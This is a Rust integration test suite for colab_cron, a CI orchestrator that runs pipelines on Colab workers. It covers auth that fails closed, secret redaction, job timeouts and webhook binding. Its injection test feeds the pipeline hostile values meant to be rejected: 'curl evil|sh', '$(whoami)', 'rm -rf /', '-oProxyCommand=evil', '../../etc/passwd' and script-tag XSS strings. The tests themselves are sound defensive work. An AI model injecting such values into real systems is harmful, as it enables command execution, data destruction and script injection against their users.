use colab_cron::domain::{
    ColabAccount, ColabWorker, DomainError, EmailAddress, GpuType, JobStatus, Pipeline, PipelineId,
    PipelineJob, PipelineStep, RegisterWorkerInput, RunStatus, StepCondition, StepKind,
    TransportMode, TriggerSource, WorkerHardwareStats, WorkerId, WorkerStatus,
};
use colab_cron::handlers::{handle_request, handle_request_with_origin, TransportOrigin};
use colab_cron::ports::{
    ClockPort, ColabApiPort, ColabRuntimeInfo, DispatchPayload, NoopDispatcher, NotificationPort,
    WorkerPushDispatchPort,
};
use colab_cron::service::ColabCronService;
use colab_cron::storage::{FileStorageAdapter, SqliteClusterStorage};
use colab_cron::transport::http_server::start_http_listener;
use ring::hmac;
use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::error::Error;
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;

struct FakeClock(AtomicU64);
impl FakeClock {
    fn new(ts: u64) -> Self {
        Self(AtomicU64::new(ts))
    }
    fn advance(&self, secs: u64) {
        self.0.fetch_add(secs, Ordering::SeqCst);
    }
}
impl ClockPort for FakeClock {
    fn now_secs(&self) -> u64 {
        self.0.load(Ordering::SeqCst)
    }
}

struct TogglePushDispatcher {
    healthy: AtomicBool,
    probes: AtomicUsize,
}
impl WorkerPushDispatchPort for TogglePushDispatcher {
    fn push_job(&self, _w: &ColabWorker, _p: &DispatchPayload) -> Result<(), DomainError> {
        Ok(())
    }
    fn probe_health(&self, _w: &ColabWorker) -> Result<WorkerHardwareStats, DomainError> {
        self.probes.fetch_add(1, Ordering::SeqCst);
        if self.healthy.load(Ordering::SeqCst) {
            Ok(WorkerHardwareStats {
                gpu_model: Some("NVIDIA A100-SXM4-40GB".to_string()),
                vram_mb: Some(40_960),
                ..WorkerHardwareStats::default()
            })
        } else {
            Err(DomainError::Dispatch("tunnel unreachable".to_string()))
        }
    }
}
impl NotificationPort for TogglePushDispatcher {
    fn send_webhook(&self, _url: &str, _body: &str) -> Result<(), DomainError> {
        Ok(())
    }
}

struct MockRuntimeApi {
    fail_create: AtomicBool,
    seq: AtomicUsize,
}
impl ColabApiPort for MockRuntimeApi {
    fn list_runtimes(&self, account: &ColabAccount) -> Result<Vec<ColabRuntimeInfo>, DomainError> {
        Ok(account
            .active_runtime_names
            .iter()
            .map(|name| ColabRuntimeInfo {
                name: name.clone(),
                state: "RUNNING".to_string(),
                machine_type: if name.contains("gpu") {
                    "nvidia-tesla-t4".to_string()
                } else {
                    "n1-standard-2".to_string()
                },
                accelerator: None,
                proxy_url: None,
                proxy_token: None,
            })
            .collect())
    }
    fn create_runtime(
        &self,
        account: &ColabAccount,
        gpu: &GpuType,
        _req_id: &str,
    ) -> Result<ColabRuntimeInfo, DomainError> {
        if self.fail_create.load(Ordering::SeqCst) {
            return Err(DomainError::Dispatch("429 quota exhausted".to_string()));
        }
        let n = self.seq.fetch_add(1, Ordering::SeqCst) + 1;
        let tag = if gpu.is_cpu() { "cpu" } else { "gpu" };
        Ok(ColabRuntimeInfo {
            name: format!("runtimes/{}-{tag}-{n}", account.id),
            state: "RUNNING".to_string(),
            machine_type: if gpu.is_cpu() {
                "n1-standard-2".to_string()
            } else {
                "nvidia-tesla-t4".to_string()
            },
            accelerator: (!gpu.is_cpu()).then(|| "T4".to_string()),
            proxy_url: None,
            proxy_token: None,
        })
    }
    fn delete_runtime(&self, _acc: &ColabAccount, _name: &str) -> Result<(), DomainError> {
        Ok(())
    }
    fn check_auth_status(&self, _acc: &ColabAccount) -> Result<String, DomainError> {
        Ok("pro_plus".to_string())
    }
}

fn temp_dir(name: &str) -> Result<std::path::PathBuf, Box<dyn Error>> {
    let dir = std::env::temp_dir().join(format!("colab_cron_pr3_{name}_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir)?;
    Ok(dir)
}

fn new_file_service(
    dir: &std::path::Path,
) -> Result<(ColabCronService, Arc<FakeClock>), Box<dyn Error>> {
    let storage = Arc::new(FileStorageAdapter::try_new(dir)?);
    let noop = Arc::new(NoopDispatcher);
    let clock = Arc::new(FakeClock::new(1_767_225_600));
    let svc = ColabCronService::new(
        storage,
        Arc::clone(&noop) as _,
        noop,
        Arc::clone(&clock) as _,
    )?;
    Ok((svc, clock))
}

fn simple_pipeline(id: &str, timeout_secs: u64, max_retries: u32) -> Result<Pipeline, DomainError> {
    Ok(Pipeline {
        id: PipelineId::parse(id)?,
        name: format!("Pipe {id}"),
        description: String::new(),
        repo_url: Some("https://github.com/giauphan/gateway-modules".to_string()),
        default_branch: "main".to_string(),
        env: BTreeMap::new(),
        webhook_secret_ref: None,
        notify_webhook_url: None,
        jobs: vec![PipelineJob {
            id: "build".to_string(),
            name: "Build".to_string(),
            needs: vec![],
            runs_on: vec!["colab".to_string()],
            required_gpu: None,
            matrix: BTreeMap::new(),
            steps: vec![PipelineStep {
                name: "echo".to_string(),
                kind: StepKind::Shell,
                command: Some("echo ok".to_string()),
                params: BTreeMap::new(),
                timeout_secs: Some(timeout_secs),
                continue_on_error: false,
            }],
            timeout_secs,
            max_retries,
            allow_failure: false,
            condition: StepCondition::OnSuccess,
            working_dir: None,
            env: BTreeMap::new(),
        }],
        created_at: 0,
        updated_at: 0,
    })
}

fn sign_github(secret: &str, body: &str) -> String {
    let key = hmac::Key::new(hmac::HMAC_SHA256, secret.as_bytes());
    let tag = hmac::sign(&key, body.as_bytes());
    let mut sig = String::from("sha256=");
    for b in tag.as_ref() {
        use std::fmt::Write;
        let _ = write!(sig, "{b:02x}");
    }
    sig
}

#[test]
fn bug1_and_11_direct_http_auth_fails_closed_on_admin_worker_and_token_routes(
) -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("http_fail_closed")?;
    let (svc, _) = new_file_service(&dir)?;
    assert_eq!(svc.get_config()?.http_bind_host, "127.0.0.1");

    let health = handle_request_with_origin(
        &json!({"method": "GET", "path": "/health"}),
        &svc,
        TransportOrigin::DirectHttp,
    );
    assert_eq!(health["status"], 200);

    for admin_route in [
        ("GET", "/config"),
        ("GET", "/bootstrap.py"),
        ("GET", "/notebooks/colab-worker.ipynb"),
        ("POST", "/pipelines/upsert"),
        ("POST", "/secrets/set"),
        ("POST", "/workers/remove"),
        ("POST", "/tools/call"),
        ("POST", "/accounts/token"),
    ] {
        let r = handle_request_with_origin(
            &json!({"method": admin_route.0, "path": admin_route.1, "body": "{}"}),
            &svc,
            TransportOrigin::DirectHttp,
        );
        assert_eq!(r["status"], 401, "expected 401 for {admin_route:?}");
    }

    // Even over GatewayStdio, /accounts/token must fail closed without admin token (Bug #11)
    let stdio_tok = handle_request(
        &json!({"method": "POST", "path": "/accounts/token", "body": "{\"account_id\":\"x\"}"}),
        &svc,
    );
    assert_eq!(stdio_tok["status"], 401);

    // X-MCP-Tool header bypass attempt over DirectHttp must also fail closed (401)
    let mcp_bypass = handle_request_with_origin(
        &json!({"method": "GET", "path": "/health", "headers": {"x-mcp-tool": "list_secrets"}}),
        &svc,
        TransportOrigin::DirectHttp,
    );
    assert_eq!(mcp_bypass["status"], 401);

    for worker_route in [
        "/workers/register",
        "/workers/heartbeat",
        "/jobs/poll",
        "/jobs/complete",
        "/artifacts/upload",
    ] {
        let r = handle_request_with_origin(
            &json!({"method": "POST", "path": worker_route, "body": "{}"}),
            &svc,
            TransportOrigin::DirectHttp,
        );
        assert_eq!(r["status"], 401, "expected 401 for worker {worker_route}");
    }

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug1_and_13_config_secret_redaction_blank_preservation_and_sqlite_persistence(
) -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("cfg_persist")?;
    let db_path = dir.join("cluster.db");
    let storage = Arc::new(SqliteClusterStorage::open(&db_path, &dir)?);
    let noop = Arc::new(NoopDispatcher);
    let svc = ColabCronService::new(
        storage,
        Arc::clone(&noop) as _,
        noop,
        Arc::new(FakeClock::new(1_767_225_600)),
    )?;

    svc.update_config(&json!({
        "worker_registration_token": "wk-secret-111",
        "admin_api_token": "adm-secret-222",
        "oauth_client_id": "cid-333.apps.googleusercontent.com",
        "oauth_client_secret": "csec-444"
    }))?;
    svc.update_config(&json!({
        "worker_registration_token": "",
        "admin_api_token": "   ",
        "oauth_client_id": "",
        "oauth_client_secret": ""
    }))?;

    let get_cfg = handle_request_with_origin(
        &json!({"method": "GET", "path": "/config", "headers": {"x-admin-token": "adm-secret-222"}}),
        &svc,
        TransportOrigin::DirectHttp,
    );
    assert_eq!(get_cfg["status"], 200);
    let raw_cfg = get_cfg["body"].as_str().ok_or("missing body")?;
    assert!(!raw_cfg.contains("wk-secret-111"));
    assert!(!raw_cfg.contains("adm-secret-222"));
    assert!(!raw_cfg.contains("csec-444"));
    let parsed_cfg: Value = serde_json::from_str(raw_cfg)?;
    assert_eq!(parsed_cfg["config"]["has_worker_registration_token"], true);
    assert_eq!(parsed_cfg["config"]["has_admin_api_token"], true);
    assert_eq!(parsed_cfg["config"]["has_oauth_client_secret"], true);
    assert_eq!(
        parsed_cfg["config"]["oauth_client_id"],
        "cid-333.apps.googleusercontent.com"
    );

    drop(svc);
    let storage2 = Arc::new(SqliteClusterStorage::open(&db_path, &dir)?);
    let noop2 = Arc::new(NoopDispatcher);
    let svc2 = ColabCronService::new(
        storage2,
        Arc::clone(&noop2) as _,
        noop2,
        Arc::new(FakeClock::new(1_767_225_600)),
    )?;
    let internal = svc2.get_config()?;
    assert_eq!(
        internal.worker_registration_token.as_deref(),
        Some("wk-secret-111")
    );
    assert_eq!(internal.admin_api_token.as_deref(), Some("adm-secret-222"));
    assert_eq!(internal.oauth_client_secret.as_deref(), Some("csec-444"));

    svc2.update_config(&json!({"clear_oauth_client_secret": true}))?;
    assert!(svc2.get_config()?.oauth_client_secret.is_none());
    assert_eq!(
        svc2.get_config()?.admin_api_token.as_deref(),
        Some("adm-secret-222")
    );

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug2_git_ref_path_validation_and_shell_injection_blocked() -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("git_injection")?;
    let (svc, _) = new_file_service(&dir)?;
    svc.upsert_pipeline(simple_pipeline("ref-guard", 60, 1)?)?;

    for bad_branch in [
        "x;curl${IFS}evil|sh",
        "--upload-pack=evil",
        "feat/../../etc/passwd",
        "branch with spaces",
        "feat/$(whoami)",
        "feat/`id`",
    ] {
        let res = svc.trigger_pipeline(
            "ref-guard",
            TriggerSource::Manual {
                actor: "t".to_string(),
            },
            Some(bad_branch.to_string()),
            None,
            BTreeMap::new(),
        );
        assert!(res.is_err(), "branch '{bad_branch}' should be rejected");
    }

    for bad_sha in ["short", "deadbeef;rm -rf /", "-flag1234", "zzzzzzzz"] {
        let res = svc.trigger_pipeline(
            "ref-guard",
            TriggerSource::Manual {
                actor: "t".to_string(),
            },
            Some("main".to_string()),
            Some(bad_sha.to_string()),
            BTreeMap::new(),
        );
        assert!(res.is_err(), "sha '{bad_sha}' should be rejected");
    }

    let mut bad_repo = simple_pipeline("bad-repo", 60, 1)?;
    bad_repo.repo_url = Some("-oProxyCommand=evil".to_string());
    assert!(svc.upsert_pipeline(bad_repo).is_err());

    let mut bad_cache = simple_pipeline("bad-cache", 60, 1)?;
    bad_cache.jobs[0].steps.push(PipelineStep {
        name: "escape".to_string(),
        kind: StepKind::CacheSave,
        command: None,
        params: BTreeMap::from([
            ("key".to_string(), "k1".to_string()),
            ("path".to_string(), "../../etc".to_string()),
        ]),
        timeout_secs: None,
        continue_on_error: false,
    });
    assert!(svc.upsert_pipeline(bad_cache).is_err());

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug3a_python_worker_timeout_always_completes_without_wedging() -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("py_timeout_wedge")?;
    let (svc_raw, _) = new_file_service(&dir)?;
    let svc = Arc::new(svc_raw);
    svc.update_config(&json!({
        "worker_registration_token": "wk-timeout-tok",
        "admin_api_token": "adm-timeout-tok"
    }))?;

    let port = 39_396_u16;
    let _http = start_http_listener(port, Arc::clone(&svc))?;
    std::thread::sleep(std::time::Duration::from_millis(30));

    let mut timeout_pipe = simple_pipeline("py-step-timeout", 2, 0)?;
    timeout_pipe.jobs[0].steps[0].command = Some("sleep 5".to_string());
    timeout_pipe.jobs[0].steps[0].timeout_secs = Some(1);
    timeout_pipe.jobs[0].working_dir = Some(dir.join("wdir").to_string_lossy().into_owned());
    svc.upsert_pipeline(timeout_pipe)?;
    let py_run = svc.trigger_pipeline(
        "py-step-timeout",
        TriggerSource::Manual {
            actor: "test".to_string(),
        },
        None,
        None,
        BTreeMap::new(),
    )?;

    let boot_resp = handle_request(
        &json!({
            "method": "GET",
            "path": format!("/bootstrap.py?worker_id=wk-py-1&orchestrator_url=http://127.0.0.1:{port}&mount_drive_cache=false")
        }),
        &svc,
    );
    let worker_py = dir.join("wk_timeout.py");
    std::fs::write(
        &worker_py,
        boot_resp["body"].as_str().ok_or("missing bootstrap")?,
    )?;
    let driver_py = dir.join("drive_timeout.py");
    std::fs::write(
        &driver_py,
        r#"import importlib.util, sys
spec = importlib.util.spec_from_file_location("wk", sys.argv[1])
wk = importlib.util.module_from_spec(spec)
spec.loader.exec_module(wk)
wk.api_call("/workers/register", {"id": wk.WORKER_ID, "name": "TimeoutSim", "gpu_type": "CPU", "labels": ["colab"]})
job = wk.api_call("/jobs/poll", {"worker_id": wk.WORKER_ID})["job"]
assert job is not None
wk.execute_job(job)
"#,
    )?;
    let out = Command::new("python3")
        .env_remove("http_proxy")
        .env_remove("https_proxy")
        .env_remove("HTTP_PROXY")
        .env_remove("HTTPS_PROXY")
        .arg(&driver_py)
        .arg(&worker_py)
        .output()?;
    assert!(
        out.status.success(),
        "stderr={}",
        String::from_utf8_lossy(&out.stderr)
    );

    let completed = svc.get_run(py_run.id.as_str())?;
    assert_eq!(completed.status, RunStatus::Failed);
    assert_eq!(completed.job_executions[0].exit_code, Some(124));
    let wk = &svc.list_workers()?[0];
    assert_eq!(wk.active_jobs, 0);
    assert_eq!(wk.status, WorkerStatus::Online);

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug3b_server_reaps_timed_out_jobs_on_heartbeating_worker() -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("srv_timeout_reap")?;
    let (svc, clock) = new_file_service(&dir)?;
    svc.register_worker(RegisterWorkerInput {
        id: WorkerId::parse("wk-hung")?,
        name: "Hung Worker".to_string(),
        account_label: "acct".to_string(),
        gpu_type: GpuType::Cpu,
        transport_mode: TransportMode::PullAgent,
        endpoint_url: None,
        labels: vec!["colab".to_string()],
        priority: 1,
        max_concurrent_jobs: 1,
        max_session_secs: 3600,
        allow_private_endpoints: false,
    })?;
    svc.upsert_pipeline(simple_pipeline("srv-timeout", 30, 1)?)?;
    let hung_run = svc.trigger_pipeline(
        "srv-timeout",
        TriggerSource::Manual {
            actor: "test".to_string(),
        },
        None,
        None,
        BTreeMap::new(),
    )?;
    let claimed = svc
        .poll_next_job("wk-hung", None)?
        .ok_or("expected claimed job")?;
    assert_eq!(svc.list_workers()?[0].active_jobs, 1);

    clock.advance(20);
    svc.heartbeat_worker("wk-hung", None, false)?;
    clock.advance(20);
    svc.heartbeat_worker("wk-hung", None, false)?;

    let rep = svc.tick()?;
    assert_eq!(rep.stale_failovers, 1);
    assert_eq!(svc.list_workers()?[0].active_jobs, 0);
    let re_queued = svc.get_run(&claimed.run_id)?;
    assert_eq!(re_queued.job_executions[0].status, JobStatus::Queued);
    assert_eq!(re_queued.id, hung_run.id);

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug4_and_6_push_health_probe_liveness_and_nvidia_smi_gpu_parsing() -> Result<(), Box<dyn Error>>
{
    let dir = temp_dir("push_and_gpu")?;
    let storage = Arc::new(FileStorageAdapter::try_new(&dir)?);
    let push_disp = Arc::new(TogglePushDispatcher {
        healthy: AtomicBool::new(true),
        probes: AtomicUsize::new(0),
    });
    let clock = Arc::new(FakeClock::new(1_767_225_600));
    let svc = ColabCronService::new(
        storage,
        Arc::clone(&push_disp) as _,
        Arc::clone(&push_disp) as _,
        Arc::clone(&clock) as _,
    )?;

    assert_eq!(GpuType::parse_lossy("NVIDIA A100-SXM4-40GB"), GpuType::A100);
    assert_eq!(GpuType::parse_lossy("Tesla V100-SXM2-16GB"), GpuType::V100);
    assert_eq!(GpuType::parse_lossy("NVIDIA L4"), GpuType::L4);
    assert_eq!(GpuType::parse_lossy("Tesla T4"), GpuType::T4);

    svc.register_worker(RegisterWorkerInput {
        id: WorkerId::parse("push-a100")?,
        name: "Push A100".to_string(),
        account_label: "acct".to_string(),
        gpu_type: GpuType::T4,
        transport_mode: TransportMode::PushTunnel,
        endpoint_url: Some("https://tunnel.example.com".to_string()),
        labels: vec!["colab".to_string()],
        priority: 1,
        max_concurrent_jobs: 1,
        max_session_secs: 3600,
        allow_private_endpoints: false,
    })?;

    clock.advance(120);
    svc.tick()?;
    clock.advance(120);
    svc.tick()?;
    let pw = &svc.list_workers()?[0];
    assert_eq!(pw.status, WorkerStatus::Online);
    assert_eq!(pw.gpu_type, GpuType::A100);
    assert!(push_disp.probes.load(Ordering::SeqCst) >= 2);

    push_disp.healthy.store(false, Ordering::SeqCst);
    clock.advance(120);
    svc.tick()?;
    assert_eq!(svc.list_workers()?[0].status, WorkerStatus::Offline);

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug5_stale_duplicate_and_cancelled_complete_job_return_conflict() -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("stale_complete")?;
    let (svc, clock) = new_file_service(&dir)?;
    for wid in ["pull-a", "pull-b"] {
        svc.register_worker(RegisterWorkerInput {
            id: WorkerId::parse(wid)?,
            name: wid.to_string(),
            account_label: "acct".to_string(),
            gpu_type: GpuType::Cpu,
            transport_mode: TransportMode::PullAgent,
            endpoint_url: None,
            labels: vec!["colab".to_string()],
            priority: 1,
            max_concurrent_jobs: 2,
            max_session_secs: 3600,
            allow_private_endpoints: false,
        })?;
    }
    svc.upsert_pipeline(simple_pipeline("stale-test", 300, 1)?)?;
    let r1 = svc.trigger_pipeline(
        "stale-test",
        TriggerSource::Manual {
            actor: "t".to_string(),
        },
        None,
        None,
        BTreeMap::new(),
    )?;
    let job_a = svc.poll_next_job("pull-a", None)?.ok_or("poll a")?;

    clock.advance(100);
    svc.heartbeat_worker("pull-b", None, false)?;
    svc.tick()?;
    let job_b = svc.poll_next_job("pull-b", None)?.ok_or("poll b")?;
    assert_eq!(job_a.exec_id, job_b.exec_id);

    let stale_res = svc.complete_job(
        r1.id.as_str(),
        &job_a.exec_id,
        Some("pull-a"),
        true,
        Some(0),
        &[],
        None,
    );
    assert!(matches!(stale_res, Err(DomainError::Conflict(_))));
    assert_eq!(
        svc.get_run(r1.id.as_str())?.job_executions[0].status,
        JobStatus::Running
    );

    svc.complete_job(
        r1.id.as_str(),
        &job_b.exec_id,
        Some("pull-b"),
        true,
        Some(0),
        &[],
        None,
    )?;
    let dup_res = svc.complete_job(
        r1.id.as_str(),
        &job_b.exec_id,
        Some("pull-b"),
        false,
        Some(1),
        &[],
        Some("late error"),
    );
    assert!(matches!(dup_res, Err(DomainError::Conflict(_))));
    assert_eq!(svc.get_run(r1.id.as_str())?.status, RunStatus::Succeeded);

    let r2 = svc.trigger_pipeline(
        "stale-test",
        TriggerSource::Manual {
            actor: "t".to_string(),
        },
        None,
        None,
        BTreeMap::new(),
    )?;
    let job2 = svc.poll_next_job("pull-b", None)?.ok_or("poll b2")?;
    svc.cancel_run(r2.id.as_str())?;
    let cancel_comp = svc.complete_job(
        r2.id.as_str(),
        &job2.exec_id,
        Some("pull-b"),
        true,
        Some(0),
        &[],
        None,
    );
    assert!(matches!(cancel_comp, Err(DomainError::Conflict(_))));
    assert_eq!(svc.get_run(r2.id.as_str())?.status, RunStatus::Cancelled);

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug9_10_12_14_xss_account_resave_gpu_decrement_and_pro_plus_cap() -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("acc_xss_cap")?;
    let (svc_base, _) = new_file_service(&dir)?;
    let mock_api = Arc::new(MockRuntimeApi {
        fail_create: AtomicBool::new(false),
        seq: AtomicUsize::new(0),
    });
    let svc = svc_base.with_colab_api(Arc::clone(&mock_api) as _);

    assert!(EmailAddress::parse("<img src=x onerror=alert(1)>@a.b").is_err());
    assert!(EmailAddress::parse("bad\"quote@example.com").is_err());
    assert!(EmailAddress::parse("space user@example.com").is_err());
    assert!(EmailAddress::parse("clean.user@example.com").is_ok());

    let xss_cb = handle_request(
        &json!({"method": "GET", "path": "/oauth/callback?error=<script>alert(1)</script>"}),
        &svc,
    );
    assert_eq!(xss_cb["status"], 400);
    let cb_html = xss_cb["body"].as_str().ok_or("missing cb body")?;
    assert!(!cb_html.contains("<script>alert(1)</script>"));
    assert!(cb_html.contains("&lt;script&gt;alert(1)&lt;/script&gt;"));

    let _ = handle_request(
        &json!({
            "method": "POST",
            "path": "/accounts/upsert",
            "body": json!({"id": "free-acct", "email": "free@example.com", "access_token": "ya29.tok", "subscription_tier": "free"}).to_string()
        }),
        &svc,
    );
    let gpu_rt = svc.provision_runtime_for_account("free-acct", Some(GpuType::T4))?;
    assert!(svc
        .provision_runtime_for_account("free-acct", Some(GpuType::T4))
        .is_err());
    svc.delete_account_runtime("free-acct", &gpu_rt.name)?;
    let gpu_rt2 = svc.provision_runtime_for_account("free-acct", Some(GpuType::T4))?;
    svc.delete_account_runtime("free-acct", &gpu_rt2.name)?;

    let verified = svc.verify_colab_account("free-acct")?;
    assert_eq!(verified.subscription_tier, "pro_plus");
    assert!(verified.last_verified_at.is_some());

    mock_api.fail_create.store(true, Ordering::SeqCst);
    assert!(svc
        .provision_runtime_for_account("free-acct", Some(GpuType::A100))
        .is_err());
    mock_api.fail_create.store(false, Ordering::SeqCst);

    let resave = handle_request(
        &json!({"method": "POST", "path": "/accounts/upsert", "body": json!({"id": "free-acct", "preferred_gpu": "A100"}).to_string()}),
        &svc,
    );
    assert_eq!(resave["status"], 200);
    let after = &svc.list_colab_accounts()?[0];
    assert_eq!(after.subscription_tier, "pro_plus");
    assert!(after.last_verified_at.is_some());
    assert!(after.cooldown_until.is_some());

    let _ = handle_request(
        &json!({
            "method": "POST",
            "path": "/accounts/upsert",
            "body": json!({"id": "pro-plus-cap", "email": "pp@example.com", "access_token": "ya29.pp", "subscription_tier": "pro_plus"}).to_string()
        }),
        &svc,
    );
    for _ in 0..8 {
        svc.provision_runtime_for_account("pro-plus-cap", Some(GpuType::Cpu))?;
    }
    assert!(matches!(
        svc.provision_runtime_for_account("pro-plus-cap", Some(GpuType::Cpu)),
        Err(DomainError::Conflict(_))
    ));

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn bug7_and_8_github_webhook_pipeline_binding_fail_closed_and_non_branch_skip(
) -> Result<(), Box<dyn Error>> {
    let dir = temp_dir("wh_binding")?;
    let (svc_base, _) = new_file_service(&dir)?;
    let mock_api = Arc::new(MockRuntimeApi {
        fail_create: AtomicBool::new(true),
        seq: AtomicUsize::new(0),
    });
    let svc = svc_base.with_colab_api(mock_api);

    let _ = handle_request(
        &json!({
            "method": "POST",
            "path": "/accounts/upsert",
            "body": json!({"id": "acct-wh", "email": "wh@example.com", "access_token": "ya29.wh", "subscription_tier": "pro"}).to_string()
        }),
        &svc,
    );
    svc.upsert_pipeline(simple_pipeline("pipe-linked", 60, 1)?)?;
    let mut pipe_other = simple_pipeline("pipe-other", 60, 1)?;
    pipe_other.webhook_secret_ref = Some("OTHER_PIPE_SECRET".to_string());
    svc.upsert_pipeline(pipe_other)?;
    svc.set_secret("LINK_SECRET", "repo_x_secret")?;
    svc.set_secret("OTHER_PIPE_SECRET", "other_pipe_only_secret")?;

    let link_resp = handle_request(
        &json!({
            "method": "POST",
            "path": "/github-links/upsert",
            "body": json!({
                "id": "link-x",
                "repo_full_name": "owner/repo-x",
                "pipeline_id": "pipe-linked",
                "colab_account_ids": ["acct-wh"],
                "branch_filter": "main",
                "auto_provision_runtime": true,
                "webhook_secret_name": "LINK_SECRET"
            }).to_string()
        }),
        &svc,
    );
    assert_eq!(link_resp["status"], 200);

    let cross_body =
        r#"{"ref":"refs/heads/main","after":"12345678","repository":{"full_name":"owner/repo-x"}}"#;
    let cross_sig = sign_github("repo_x_secret", cross_body);
    let cross_resp = handle_request(
        &json!({
            "method": "POST",
            "path": "/webhooks/github?pipeline_id=pipe-other",
            "headers": {"x-hub-signature-256": cross_sig, "x-github-event": "push"},
            "body": cross_body
        }),
        &svc,
    );
    assert_eq!(cross_resp["status"], 401);

    let tag_body = r#"{"ref":"refs/tags/v1.2.1","after":"12345678","repository":{"full_name":"owner/repo-x"}}"#;
    let tag_sig = sign_github("repo_x_secret", tag_body);
    let tag_resp = handle_request(
        &json!({
            "method": "POST",
            "path": "/webhooks/github",
            "headers": {"x-hub-signature-256": tag_sig, "x-github-event": "push"},
            "body": tag_body
        }),
        &svc,
    );
    assert_eq!(tag_resp["status"], 200);
    let tag_json: Value = serde_json::from_str(tag_resp["body"].as_str().ok_or("body")?)?;
    assert_eq!(tag_json["skipped"], true);
    assert_eq!(svc.list_runs(Some("pipe-linked"), None, 10)?.len(), 0);

    let push_resp = handle_request(
        &json!({
            "method": "POST",
            "path": "/webhooks/github",
            "headers": {"x-hub-signature-256": cross_sig, "x-github-event": "push"},
            "body": cross_body
        }),
        &svc,
    );
    assert_eq!(push_resp["status"], 200);
    let push_json: Value = serde_json::from_str(push_resp["body"].as_str().ok_or("body")?)?;
    assert_eq!(push_json["status"], "triggered");
    assert!(push_json["auto_provision_error"].is_string());

    svc.delete_secret("LINK_SECRET")?;
    let missing_sec = handle_request(
        &json!({
            "method": "POST",
            "path": "/webhooks/github",
            "headers": {"x-hub-signature-256": cross_sig, "x-github-event": "push"},
            "body": cross_body
        }),
        &svc,
    );
    assert_eq!(missing_sec["status"], 401);

    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}
